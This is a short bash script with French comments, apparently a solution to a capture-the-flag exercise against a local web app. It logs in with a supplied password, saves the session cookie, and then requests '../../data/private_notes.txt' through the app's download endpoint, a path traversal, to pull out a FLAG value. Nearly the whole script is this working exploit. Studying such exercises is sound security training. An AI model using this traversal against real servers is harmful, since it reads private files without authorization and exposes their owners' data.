#!/usr/bin/env bash

EMAIL="benjamin@student.42.tech"
LINK="http://localhost:4942"

#Besoin du mdp pour faire un curl de connection et avoir le token dans le cookie
if [ "$#" -ne 1 ]; then
    echo "usage: bash script.sh <mdp>" >&2
    exit 1
fi


#Connection avec le mdp
curl -i -c "cookies.txt" -X POST "$LINK/login" \
  --data-urlencode "identity=$EMAIL" \
  --data-urlencode "password=$1"

curl -i -b "cookies.txt" -X GET "$LINK/projects/download?file=../../data/private_notes.txt"

#On recupere le flag dans le fichier interne lu via le path traversal
echo
echo "Flag :"
curl -s -b "cookies.txt" "$LINK/projects/download?file=../../data/private_notes.txt" | grep -oE "FLAG\{[^}]+\}"
